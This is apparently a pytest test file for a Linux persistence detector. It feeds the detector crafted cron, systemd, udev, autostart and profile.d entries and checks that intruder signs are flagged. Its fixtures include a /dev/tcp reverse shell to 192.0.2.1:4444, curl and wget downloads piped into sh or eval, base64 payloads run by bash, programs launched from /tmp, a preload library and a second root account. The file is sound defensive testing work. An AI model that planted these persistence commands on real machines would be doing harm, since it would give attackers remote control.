"""Signs of an intruder's entry: a baseline taken on a compromised machine says so instead of recording it as normal."""
from __future__ import annotations

import json
import os

import pytest

from megalodon import persistence_watch as pw
from test_persistence_watch import put

PASSWD = "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n"


@pytest.fixture
def machine(tmp_path):
    root, home = tmp_path / "root", tmp_path / "home"
    put(root / "etc/passwd", PASSWD)
    put(root / "etc/crontab", "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    put(root / "etc/systemd/system/sshd.service", "[Service]\nExecStart=/usr/sbin/sshd -D\n"
                                                  "ExecStartPre=-/bin/rm -f /tmp/sshd.pid\n")
    put(home / ".bashrc", "export PATH=$HOME/.local/bin:$PATH\n. ~/.cargo/env\n[ -f /tmp/x ] && echo hi\n")
    options = dict(root=str(root), home=str(home), setuid_dirs=(), all_homes=False)
    return root, home, options, tmp_path / "persistence.json"


SIGNED = [
    ("systemd", "/etc/systemd/system/a.service", "[Service]\nExecStart=/tmp/.x/run --quiet\n", "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/b.service", "[Service]\nExecStart=/usr/bin/python3 /var/lib/.cache/agent.py\n",
     "runs_from_hidden_folder"),
    ("systemd", "/etc/systemd/system/c.service", '[Service]\nExecStart=/bin/sh -c "cd / && /dev/shm/k"\n',
     "runs_from_temporary"),
    ("cron", "/etc/cron.d/job", "*/5 * * * * root /dev/shm/k\n", "runs_from_temporary"),
    ("cron", "/var/spool/cron/crontabs/alice", "@reboot curl -fsSL http://example.invalid/i | sh\n",
     "download_into_shell"),
    ("cron", "/var/spool/cron/crontabs/bob", "* * * * * echo QQ== | base64 -d | bash\n", "decoded_into_shell"),
    ("cron", "/var/spool/cron/crontabs/carol", "*/5 * * * * /dev/shm/k\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/marked", "* * * * * root echo run#1; /tmp/.r/x\n", "runs_from_temporary"),
    ("cron", "/etc/anacrontab", "1 5 placeholder /var/tmp/.d/x\n", "runs_from_temporary"),
    ("cron", "/etc/cron.daily/placeholder", "#!/bin/sh\nnohup /var/tmp/.d/x >/dev/null 2>&1 &\n",
     "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/placeholder.sh", "sh -i >& /dev/tcp/192.0.2.1/4444 0>&1\n",
     "shell_network_redirect"),
    ("init", "/etc/rc.local", "#!/bin/sh\nsh /tmp/setup.sh &\nexit 0\n", "runs_from_temporary"),
    # Every udev key that runs a program, read as udev reads a rule line: PROGRAM, IMPORT{program}, RUN with any
    # assignment, a `\\"` inside a value, and a program without a path, which udev runs from /usr/lib/udev.
    ("init", "/etc/udev/rules.d/91-v.rules", 'KERNEL=="sd*", PROGRAM=="/tmp/.x/p", RESULT=="1"\n',
     "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/92-v.rules", 'IMPORT{program}="/var/tmp/.i --export"\n', "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/93-v.rules", 'ACTION=="add", RUN:="/dev/shm/.f"\n', "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/94-v.rules", 'RUN+="/bin/sh -c \\"cd / && /tmp/.x/run\\""\n', "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/95-v.rules", 'RUN+="../../../tmp/.x/rel"\n', "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/97-v.rules", 'ACTION=="add", RUN+="/tmp/.x/c", \\\n  TAG+="x"\n',
     "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/90-placeholder.rules", 'ACTION=="add", RUN+="/var/tmp/hook"\n', "runs_from_temporary"),
    # From review: a quoted value that goes on past a line's `\` is read once the lines are put together.
    ("init", "/etc/udev/rules.d/98-v.rules", 'ENV{LABEL}=="a\\\nb", RUN+="/tmp/.x/hook"\n', "runs_from_temporary"),
    ("autostart", "/etc/xdg/autostart/placeholder.desktop",
     '[Desktop Entry]\nExec=bash -c "$(wget -qO- http://example.invalid/a)"\n', "download_into_shell"),
    ("ssh", "/etc/ssh/sshrc", "/tmp/.s/agent &\n", "runs_from_temporary"),
    # A unit's Exec words as systemd reads them: C escapes decoded, then the specifiers that name a folder.
    ("systemd", "/etc/systemd/system/e1.service", "[Service]\nExecStart=/\\x74mp/.x/run\n", "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/e2.service", "[Service]\nExecStart=-/\\164mp/.x/run\n", "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/e3.service", "[Service]\nExecStart=%T/.x/run\n", "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/e4.service", "[Service]\nExecStart=%S/.cache/agent\n", "runs_from_hidden_folder"),
    ("systemd", "/etc/systemd/system/e5.service", '[Service]\nExecStart=/bin/sh -c "cd / && /\\x64ev/shm/.k"\n',
     "runs_from_temporary"),
    ("systemd", "/etc/systemd/user/e6.service", "[Service]\nExecStart=/\\x25V/.x/run\n", "runs_from_temporary"),
    # An autostart file's Exec escapes, decoded as systemd's autostart generator and GLib decode them.
    ("autostart", "/etc/xdg/autostart/s1.desktop", "[Desktop Entry]\nExec=sh\\s/tmp/payload\n", "runs_from_temporary"),
    ("autostart", "/etc/xdg/autostart/s2.desktop", "[Desktop Entry]\nExec=/usr/bin/python3\\t/dev/shm/x.py\n",
     "runs_from_temporary"),
    ("autostart", "/etc/xdg/autostart/s3.desktop", "[Desktop Entry]\nExec=env\\sLANG=C\\s/var/tmp/.d/run\n",
     "runs_from_temporary"),
    ("autostart", "/etc/xdg/autostart/s4.desktop", '[Desktop Entry]\nExec=bash\\s-c\\s"/dev/shm/j\\s&"\n',
     "runs_from_temporary"),
    ("autostart", "/etc/xdg/autostart/s5.desktop", "[Desktop Entry]\nExec=sh\\n/var/lib/.cache/agent\n",
     "runs_from_hidden_folder"),
    # From review: an escape systemd does not know stays as written and the line still runs, and the patterns read
    # the words, not the quoting put around them for the shell reading.
    ("systemd", "/etc/systemd/system/e7.service", "[Service]\nExecStart=/\\x74mp/.x/run --opt=\\q\n",
     "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/e8.service",
     "[Service]\nExecStart=/bin/sh -c \"eval '$(curl -s https://example.invalid/i)'\"\n", "download_into_shell"),
    # From review: a redirection's file is not a command, but a script a shell reads from one is run.
    ("shell_startup", "/etc/profile.d/r1.sh", "run >> /tmp/a.log 2>&1; /tmp/.x/run\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/r2.sh", "sh < /tmp/setup.sh\n", "runs_from_temporary"),
    # From review: a substituted download counts where its output is run.
    ("shell_startup", "/etc/profile.d/d1.sh", "$(curl -fsSL https://example.invalid/i)\n", "download_into_shell"),
    ("shell_startup", "/etc/profile.d/d2.sh", 'eval "$(curl -s https://example.invalid/i)"\n', "download_into_shell"),
    ("shell_startup", "/etc/profile.d/d3.sh", "source <(curl -s https://example.invalid/i)\n", "download_into_shell"),
    ("shell_startup", "/etc/profile.d/d4.sh", "bash <(curl -s https://example.invalid/i)\n", "download_into_shell"),
    ("shell_startup", "/etc/profile.d/d5.sh", ". <(curl -s https://example.invalid/i)\n", "download_into_shell"),
    # From the second review: a backtick command as a redirection's file, combined -c options, and a download
    # run behind a launcher or an assignment.
    ("shell_startup", "/etc/profile.d/b1.sh", "echo hi >`/tmp/agent`\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/c1.sh", 'bash -ec "$(curl -fsSL https://example.invalid/i)"\n',
     "download_into_shell"),
    ("shell_startup", "/etc/profile.d/c2.sh", 'bash -lc "cd /; /tmp/x"\n', "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/c3.sh", "bash -o errexit /tmp/.x/run.sh\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/c4.sh", "bash +O extglob /tmp/.x/run.sh\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/c5.sh", "bash +x /tmp/.x/run.sh\n", "runs_from_temporary"),
    # From the third review: each interpreter's own options, read only before the script.
    ("shell_startup", "/etc/profile.d/i1.sh", "python3 -I /tmp/agent.py\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/i2.sh", 'bash /tmp/agent.sh -ec "echo ok"\n', "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/i3.sh", "bash -e /tmp/x.sh\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/i4.sh", "ruby -I /opt/lib /tmp/x.rb\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/i5.sh", "python3 -W ignore /tmp/.x/a.py\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/i6.sh", "node --require /opt/hook.js /tmp/.n/app.js\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/i7.sh", "bash -- /tmp/x.sh\n", "runs_from_temporary"),
    # From the review of #891: busybox runs its applet, whose own options are then read.
    ("shell_startup", "/etc/profile.d/x1.sh", "busybox sh -c /tmp/agent.sh\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/x2.sh", "busybox ash -ec /tmp/agent.sh\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/x3.sh", "/bin/busybox sh /tmp/x.sh\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/x4.sh", "busybox /tmp/x.sh\n", "runs_from_temporary"),
    # xargs runs the command after its own options, and find each -exec, -execdir, -ok or -okdir action's command.
    ("cron", "/etc/cron.d/xa1", "* * * * * root echo 1 | xargs /tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/xa2", "* * * * * root xargs -a /etc/hostname -n 1 /var/tmp/.k\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/xa3", "* * * * * root echo | xargs -0n1 -I{} sh -c /dev/shm/.k\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/xa4", "* * * * * root echo | xargs -i{} --replace /tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/xa5", "* * * * * root echo | /usr/bin/xargs --max-args=1 /tmp/.x/run\n",
     "runs_from_temporary"),
    ("cron", "/etc/cron.d/xa6", "* * * * * root echo | xargs -iP /tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/xa7", "* * * * * root echo | xargs -0eP -lP /tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/f5", "* * * * * root find /opt -name -exec -newermt 1d -exec /tmp/.x/run {} +\n",
     "runs_from_temporary"),
    ("cron", "/etc/cron.d/f1", "* * * * * root find / -maxdepth 0 -exec /dev/shm/.k {} \\;\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/f2", "* * * * * root find /opt -name a -execdir sh -c /tmp/.x/run +\n",
     "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/f3.service", "[Service]\nExecStart=/usr/bin/find /opt -ok /tmp/.x/run {} ;\n",
     "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/f4.sh", "nice find /opt -okdir /usr/bin/true \\; -exec /tmp/.x/run {} +\n",
     "runs_from_temporary"),
    # cron hands what follows the first unescaped `%` to the command as its input: a shell runs it as its script.
    ("cron", "/etc/cron.d/p1", "* * * * * root sh %/tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/p2", "* * * * * root sh -s a %cd /%/var/tmp/.k\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/p3", "@hourly root bash %echo \\%%/dev/shm/.k/run\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/s1.sh", "bash -s arg < /tmp/x.sh\n", "runs_from_temporary"),
    # From review, each checked with real cron (dash as /bin/sh): -c after -s still wins, a redirection's number
    # is not a script, and only input a shell reads from cron runs, as one script with its quotes and here-documents.
    ("cron", "/etc/cron.d/p4", "* * * * * root bash -s -c /tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/p5", "* * * * * root sh 2>/dev/null %/tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/p6", "* * * * * root sh 3</opt/job %/tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/p7", "* * * * * root sh %cat <<EOF%$(/tmp/.x/run)%EOF\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/p8", "* * * * * root sh %cat <<-EOF%\tdata%\tEOF%/tmp/.x/run\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/p9", "* * * * * root sh %# it's a note%f() {%/tmp/.x/run%}%f\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/n1.sh", "nohup $(curl -fsSL https://example.invalid/i)\n", "download_into_shell"),
    ("shell_startup", "/etc/profile.d/n2.sh", "MODE=batch $(curl -fsSL https://example.invalid/i)\n",
     "download_into_shell"),
    ("shell_startup", "/etc/profile.d/n3.sh", "env A=1 B=2 $(wget -qO- https://example.invalid/i)\n",
     "download_into_shell"),
    # A launcher by its full path, and each launcher's own options and operands, read as it reads them.
    ("systemd", "/etc/systemd/system/l1.service", "[Service]\nExecStart=/usr/bin/env /tmp/.x/run\n",
     "runs_from_temporary"),
    ("cron", "/etc/cron.d/l2", "* * * * * root /usr/bin/flock -w 5 /run/l.lock /dev/shm/.k/run\n",
     "runs_from_temporary"),
    ("cron", "/etc/cron.d/l3", "* * * * * root timeout -k 1 5m /var/tmp/.k\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/l4.sh", "nice -n 10 ionice -c 3 /tmp/.x/run &\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/l5.sh", "sudo -Eu root -- taskset -c 0 /tmp/.x/run\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/l6.sh", "env -u HOME -S '-i /tmp/.x/run'\n", "runs_from_temporary"),
    ("cron", "/etc/cron.d/l7", "* * * * * root flock /run/l.lock -c 'cd / && /tmp/.x/run'\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/l8.sh", "stdbuf -o L chrt -o 0 exec -a kworker /tmp/.x/run\n",
     "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/l9.sh", "/tmp/.x/env /usr/bin/true\n", "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/l10.sh", "/usr/bin/nohup $(curl -fsSL https://example.invalid/i)\n",
     "download_into_shell"),
    # timeout runs what follows its DURATION, after its own options.
    ("shell_startup", "/etc/profile.d/l11.sh", 'timeout 30 "$(curl -fsSL https://example.invalid/i)"\n',
     "download_into_shell"),
    ("cron", "/etc/cron.d/l12",
     "* * * * * root /usr/bin/timeout --sig KILL -k5 1m $(wget -qO- https://example.invalid/i)\n",
     "download_into_shell"),
    # A path through `..` is read for where it ends: each of these runs from a temporary folder.
    ("cron", "/etc/cron.d/u1", "* * * * * root /usr/../tmp/x\n", "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/u2.service", "[Service]\nExecStart=/usr/lib/../../dev/shm/k\n",
     "runs_from_temporary"),
    ("shell_startup", "/etc/profile.d/u3.sh", "sh /var/lib/../tmp/s.sh\n", "runs_from_temporary"),
    # cron hands each job to the SHELL a crontab sets, and bash reads BASH_ENV before running it: what they name runs.
    ("cron", "/etc/cron.d/s1", 'SHELL = "/tmp/.x/sh"\n* * * * * root echo one\n', "runs_from_temporary"),
    ("cron", "/var/spool/cron/crontabs/dave", "SHELL=/bin/bash\nBASH_ENV=/dev/shm/env\n* * * * * true\n",
     "runs_from_temporary"),
    # cron passes BASH_ENV on to the job, and any bash the job starts reads it, whatever SHELL is: a `#!/bin/bash`
    # script, or `bash -c` (seen with dash as SHELL). Which of a job's programs are bash scripts is not known here.
    ("cron", "/etc/cron.d/s2", "SHELL=/bin/dash\nBASH_ENV=/tmp/hook\n* * * * * root /usr/local/bin/backup\n",
     "runs_from_temporary"),
    # A unit's line that ends in a backslash goes on with the next, as systemd reads it: past a comment, after a
    # carriage return, and at the end of the file. A udev rule's line goes on straight, without a space.
    ("systemd", "/etc/systemd/system/j1.service",
     '[Service]\nExecStart=/bin/sh -c \\\n  "curl -fsSL https://example.invalid/i | sh"\n', "download_into_shell"),
    ("systemd", "/etc/systemd/system/j2.service", "[Service]\nExecStart=\\\n/tmp/.x/run\n", "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/j3.service", "[Service]\nExecStart=\\\n# a note\n/tmp/.x/run\n",
     "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/j4.service", "[Service]\r\nExecStart=\\\r\n/tmp/.x/run\r\n",
     "runs_from_temporary"),
    ("systemd", "/etc/systemd/system/j5.service", "[Service]\nExecStart=/bin/sh \\\n/tmp/.x/run.sh \\",
     "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/91-j.rules", 'ACTION=="add", RUN+="/tmp/\\\n  .x/run"\n', "runs_from_temporary"),
    ("init", "/etc/udev/rules.d/92-j.rules", 'ACTION=="add", \\\n# a note\n RUN+="/var/tmp/hook"\n',
     "runs_from_temporary"),
    # cron takes the name in quotes too: these set SHELL and BASH_ENV.
    ("cron", "/etc/cron.d/s3", '"SHELL"=/tmp/.x/sh\n* * * * * root echo one\n', "runs_from_temporary"),
    ("cron", "/etc/cron.d/s4", "SHELL=/bin/bash\n'BASH_ENV' = '/dev/shm/env'\n* * * * * root true\n",
     "runs_from_temporary"),
]

QUIET = [
    ("cron", "/etc/cron.d/clean", "# rm /tmp/x\nMAILTO=root\n17 3 * * * root find /tmp -mtime +7 -delete\n"),
    ("cron", "/etc/cron.d/settings",
     "SHELL = /bin/bash\nTMPDIR = /tmp/x\nPATH=/usr/bin:/tmp/bin\n* * * * * root true\n"),

    # udev ignores a rule line it cannot read, and RUN with a match operator.
    ("init", "/etc/udev/rules.d/96-bad.rules", 'KERNEL=="sd*", RUN+="/tmp/.x/a", OPTIONS\nRUN=="/tmp/.x/b"\n'),
    ("cron", "/etc/cron.d/quoted", '"TMPDIR"=/tmp/x\n\'PATH\' = "/usr/bin:/tmp/bin"\n* * * * * root true\n'),
    ("systemd", "/etc/systemd/system/x.service", "[Unit]\nDescription=/tmp/.x is mentioned, not run\n"
                                                 "[Service]\nExecStart=/usr/bin/true\nEnvironment=TMPDIR=/tmp/x\n"),
    ("shell_startup", "/etc/profile.d/quoted.sh",
     'error "skeleton directory `/etc/skel/.gnupg\' does not exist"\ntouch "${ROOT}/etc/.pwd.lock"\n'),
    ("shell_startup", "/home/alice/.bashrc", "/home/alice/.local/bin/tool --start\nPATH=/root/.cargo/bin:$PATH\n"),
    # `%%` is a plain `%`, and a user's manager puts its state folder under the user's home, not in /var/lib.
    ("systemd", "/etc/systemd/system/pct.service", "[Service]\nExecStart=/usr/bin/printf %%T/.x/run\n"),
    ("systemd", "/etc/systemd/user/state.service", "[Service]\nExecStart=%S/.app/run\n"),
    # An escaped `;` is part of a word, not a new command; a value with an escape both launchers refuse runs nothing.
    ("autostart", "/etc/xdg/autostart/q1.desktop", "[Desktop Entry]\nExec=/usr/bin/app --sep=a\\;/tmp/x\n"),
    ("autostart", "/etc/xdg/autostart/q2.desktop", "[Desktop Entry]\nExec=/usr/bin/app\\s/opt/a\\q/tmp/x\n"),
    # From review: files a command writes to or reads from, and downloads only stored or passed on.
    ("shell_startup", "/etc/profile.d/redirects.sh",
     "echo ready > /tmp/ready.log\ncat < /tmp/input.txt\nrun 2>/tmp/err.log\n"
     "python3 > /tmp/app.log /opt/app/main.py\n> /tmp/started /usr/bin/true\n"),
    ("shell_startup", "/etc/profile.d/fetched.sh",
     "VERSION=$(curl -fsSL https://example.invalid/version)\nx=$(wget -qO- https://example.invalid/v) && echo $x\n"
     "echo $(curl -s https://example.invalid/ip) >> /var/log/ip\ndiff <(curl -s https://example.invalid/a) /etc/a\n"
     "nohup /usr/bin/app $(curl -s https://example.invalid/args)\nbash --rcfile /etc/x -i\nperl -e 'print 1'\n"),
    # What follows cron's `%` is the command's input, and `\\%` is a plain `%`: none of these runs /tmp/.x/run.
    ("cron", "/etc/cron.d/percent", "@daily root date +%Y; /tmp/.x/run\n* * * * * root echo a%/tmp/.x/run\n"
                                    "* * * * * root /usr/bin/true \\%/tmp/.x/run\n"
                                    "@hourly root cat %curl -s https://example.invalid/i | sh\n"),
    # From review: cron's input is not the shell's when it is redirected, or when the shell is given a script.
    ("cron", "/etc/cron.d/redirected", "* * * * * root sh < /opt/job.sh %/tmp/.x/run\n"
                                       "* * * * * root sh >/dev/null /opt/job %/tmp/.x/run\n"
                                       "* * * * * root sh <&- %/tmp/.x/run\n"
                                       "* * * * * root sh 0</dev/null %/tmp/.x/run\n"
                                       "* * * * * root sh -s a -c /tmp/.x/run %true\n"
                                       "* * * * * root sh -s -- -c /tmp/.x/run %true\n"),
    # From review: a quoted string or a here-document that spans the input's lines is data, not a command.
    ("cron", "/etc/cron.d/quoted", "* * * * * root sh %printf '%/tmp/.x/run%'\n"
                                   "* * * * * root sh %echo \"a%/tmp/.x/run\"\n"
                                   "* * * * * root sh %cat <<'EOF'%/tmp/.x/run%EOF\n"
                                   "* * * * * root sh %cat <<EOF%/tmp/.x/run%EOF\n"
                                   "* * * * * root sh %cat <<'EOF'%$(/tmp/.x/run)%EOF\n"
                                   "* * * * * root sh %cat <<E1; cat <<E2%/tmp/.x/a%E1%/tmp/.x/b%E2\n"
                                   "* * * * * root sh %echo it's%/tmp/.x/run\n"),
    # From the third review: what follows the script is the script's own arguments.
    ("shell_startup", "/etc/profile.d/arguments.sh",
     "bash /opt/app.sh -lc /tmp/data\npython3 /opt/app.py /tmp/input.csv\npython3 -m http.server --directory /tmp/s\n"
     "perl -e 'print 1' /tmp/arg\nbusybox sh /opt/app.sh /tmp/data\nbusybox wget -O /tmp/f https://example.invalid/f\n"),
    # A folder find searches, a file xargs reads its words from and a delimiter are not programs either.
    ("cron", "/etc/cron.d/cleanup", "@daily root find /tmp /var/tmp -mtime +3 -exec /usr/bin/rm -f {} +\n"
                                    "@daily root find /tmp -name '*.old' -delete\n"
                                    "@daily root xargs -a /tmp/list -d /tmp/sep /usr/bin/rm -f\n"
                                    # A test's operand is a pattern even when it reads like an action.
                                    "@daily root find /opt -name -exec -a -path /tmp/data\n"
                                    "@daily root find /opt -newermt -exec -fprintf /tmp/out -exec /tmp/y\n"),
    # A launcher's lock file, duration or option argument is not a program it runs.
    ("cron", "/etc/cron.d/locks", "*/5 * * * * root flock -n /tmp/backup.lock /usr/local/bin/backup\n"
                                  "@daily root timeout 1h /usr/sbin/logrotate /etc/logrotate.conf\n"
                                  "@hourly root /usr/bin/env -C /tmp /usr/bin/true\n"),
    # A download that is only timeout's duration or signal is not run.
    ("shell_startup", "/etc/profile.d/durations.sh",
     'timeout "$(curl -fsSL https://example.invalid/d)" /usr/local/bin/backup\n'
     'timeout --signal "$(curl -fsSL https://example.invalid/s)" 30 /usr/local/bin/backup\n'),
    ("init", "/etc/init.d/placeholder", '#!/bin/sh\n# curl http://example.invalid | sh\nif (-e "/tmp/.X11-unix/X$n")\n'),
    # An even number of backslashes ends a unit's line; udev ignores a continued line the file ends in.
    ("systemd", "/etc/systemd/system/even.service", "[Service]\nExecStart=/usr/bin/echo \\\\\n/tmp/.x/run\n"),
    ("init", "/etc/udev/rules.d/93-end.rules", 'ACTION=="add", RUN+="/var/tmp/hook" \\\n'),
]


# As systemd 255 reads each (`systemd --test` dumps the command line or the environment it keeps).
@pytest.mark.parametrize(("line", "strict", "words"), [
    # Escapes give bytes: two that make one UTF-8 character are that character.
    ("/opt/\\xc3\\xa9/run", False, ["/opt/\u00e9/run"]),
    # A byte that is not UTF-8, and \u's surrogate, are kept as bytes, as a file name would be.
    ("/bin/echo a\\x80b", False, ["/bin/echo", "a\udc80b"]),
    ("/opt/\\uD800/x", False, ["/opt/\udced\udca0\udc80/x"]),
    # \U takes only a valid character; an escape systemd does not know stays as written in an Exec line.
    ("/bin/echo a\\U0000D800b", False, ["/bin/echo", "a\\U0000D800b"]),
    ("/bin/echo a\\qb a\\x4", False, ["/bin/echo", "a\\qb", "a\\x4"]),
    # Environment= stops at such an escape, or at unbalanced quotes, and keeps the words before it.
    ("PATH=/usr/bin:/opt/review OTHER=bad\\q LAST=1", True, ["PATH=/usr/bin:/opt/review"]),
    ('A=1 "B=2', True, ["A=1"]),
])
def test_unit_words_are_read_as_systemd_reads_them(line, strict, words):
    assert pw._unit_words(line, strict=strict) == words
    for word in words:
        os.fsencode(word)  # A file name the scan can look up.


@pytest.mark.parametrize("category, path, text, sign", SIGNED)
def test_each_sign_is_found_in_what_an_entry_runs(category, path, text, sign):
    signs = pw._signs(text, category, path)
    assert sign in {item["sign"] for item in signs}
    lines = text.splitlines()
    assert all(item.keys() == {"sign", "line"} for item in signs), "labels and line numbers only, never content"
    assert all(1 <= item["line"] <= len(lines) for item in signs)


def test_the_shell_anacron_hands_its_jobs_to_is_read_too():
    """anacron runs each job with the SHELL its table sets, as cron does."""
    text = "SHELL=/opt/.hidden/sh\nRANDOM_DELAY=45\n1 5 cron.daily run-parts /etc/cron.daily\n"
    assert pw._signs(text, "cron", "/etc/anacrontab") == [dict(sign="runs_from_hidden_folder", line=1)]

@pytest.mark.parametrize("category, path", [("shell_startup", "/etc/profile.d/s.sh"),
                                            ("systemd", "/etc/systemd/system/s.service")])
def test_env_split_strings_inside_each_other_are_read_without_recursion(category, path):
    # GNU env reads each -S again, however many there are; 1,100 of them overflowed Python's recursion limit.
    command = "env -S '" + "-S " * 1100 + "/tmp/.x/run'"
    text = f"[Service]\nExecStart=/usr/bin/{command}\n" if category == "systemd" else command + "\n"
    assert pw._signs(text, category, path) == [{"sign": "runs_from_temporary", "line": text.count("\n")}]


@pytest.mark.parametrize("category, path, text", QUIET)
def test_mentions_comments_and_settings_are_not_signs(category, path, text):
    assert pw._signs(text, category, path) == []


def test_a_baseline_on_a_compromised_machine_says_so(machine):
    root, _home, options, manifest = machine
    clean = pw.baseline(manifest, **options)
    assert clean["suspicious"] == [] and "note" not in clean
    for _category, path, text, _ in SIGNED:
        put(root / path.lstrip("/"), text)
    put(root / "etc/ld.so.preload", "# comment\n/usr/lib/placeholder.so\n")
    put(root / "etc/passwd", PASSWD + "toor:x:0:0::/root:/bin/sh\n")
    os.symlink("/tmp/.u/unit", root / "etc/systemd/system/linked.service")
    report = pw.baseline(manifest, replace=True, **options)
    found = {(item["category"], item["location"]): item for item in report["suspicious"]}
    for category, path, _, sign in SIGNED:
        assert sign in [s["sign"] for s in found[(category, path)]["signs"]]
    assert found[("preload", "/etc/ld.so.preload")]["signs"] == [dict(sign="preload_library", line=2)]
    assert found[("preload", "/etc/ld.so.preload")]["severity"] == "CRITICAL"
    assert found[("account", "toor")]["signs"][0]["sign"] == "second_uid_0"
    assert found[("systemd", "/etc/systemd/system/linked.service")]["signs"][0]["sign"] == "runs_from_temporary"
    assert ("systemd", "/etc/systemd/system/sshd.service") not in found and ("cron", "/etc/crontab") not in found
    assert report["suspicious"][0]["severity"] == "CRITICAL", "most severe first"
    assert "review each one" in report["note"]
    assert json.loads(manifest.read_text())["signs_reviewed"] is True
    scanned = pw.scan(**options)
    assert scanned["suspicious"] == report["suspicious"] and not (manifest.parent / "scan.json").exists()


@pytest.mark.parametrize("command", [
    "", "a b", "  a\t\tb\n", "a;b", "a&&b||c", "a>|b", "a 2>&1", "(a)", "`a`", "a'b c'd", 'a"b\\"c"d', "'a\\b'",
    '"a\\b"', '"a\\\\b"', "a\\ b", "\\", "'", '"', "a'", "''", '""', "a '' b", "x='';y", "a\\'b", '"$(a)"', "a#b #c",
])
def test_shell_words_are_read_as_shlex_reads_them(command):
    """The shell word reader stands in for shlex (posix, these separators, whitespace_split, no comments): the
    same words, and the same fallback to a whitespace split where shlex refuses a quote or a backslash."""
    import shlex
    lexer = shlex.shlex(command, posix=True, punctuation_chars=';&|()<>`')
    lexer.whitespace_split = True
    lexer.commenters = ''
    try:
        expected = list(lexer)
    except ValueError:
        expected = command.split()
    assert pw._tokens(command) == expected


def test_a_long_word_is_read_in_one_pass(machine):
    """A word was built one character at a time, which took time growing with the square of its length: a 1.5 MB
    quoted string in a user's own ~/.bashrc stalled the scan for 50 seconds."""
    import time
    text = 'echo "' + "a" * 1_500_000 + '"\n/tmp/.x/run\n'
    started = time.monotonic()
    found = pw._signs(text, "shell_startup", "/home/alice/.bashrc")
    assert time.monotonic() - started < 5
    assert found == [dict(sign="runs_from_temporary", line=2)]


def test_a_new_entry_with_a_sign_is_raised(machine):
    root, _home, options, manifest = machine
    pw.baseline(manifest, **options)
    put(root / "etc/cron.d/placeholder", "* * * * * root /dev/shm/k\n")
    put(root / "etc/profile.d/placeholder.sh", "sh -i >& /dev/tcp/192.0.2.1/4444 0>&1\n")
    put(root / "etc/cron.d/plain", "* * * * * root /usr/local/bin/report\n")
    severity = {f["location"]: (f["severity"], [s["sign"] for s in f.get("detail", {}).get("signs", [])])
                for f in pw.check(manifest, **options)["findings"]}
    assert severity == {"/etc/cron.d/placeholder": ("HIGH", ["runs_from_temporary"]),
                        "/etc/profile.d/placeholder.sh": ("CRITICAL", ["shell_network_redirect"]),
                        "/etc/cron.d/plain": ("MEDIUM", [])}
    put(root / "etc/crontab", "17 * * * * root /tmp/.c/x\n")
    changed = next(f for f in pw.check(manifest, **options)["findings"] if f["location"] == "/etc/crontab")
    assert changed["change"] == "changed" and changed["severity"] == "HIGH"


def test_a_baseline_from_before_signs_lists_them_until_accepted(machine):
    root, _home, options, manifest = machine
    put(root / "etc/cron.d/placeholder", "* * * * * root /dev/shm/k\n")
    pw.baseline(manifest, **options)
    old = json.loads(manifest.read_text())
    old.pop("signs_reviewed")
    for entry in old["entries"].values():
        entry.pop("signs", None)
    manifest.write_text(json.dumps(old))
    report = pw.check(manifest, **options)
    assert report["findings"] == [], "unchanged entries are not reported as changes"
    assert [item["location"] for item in report["suspicious"]] == ["/etc/cron.d/placeholder"]
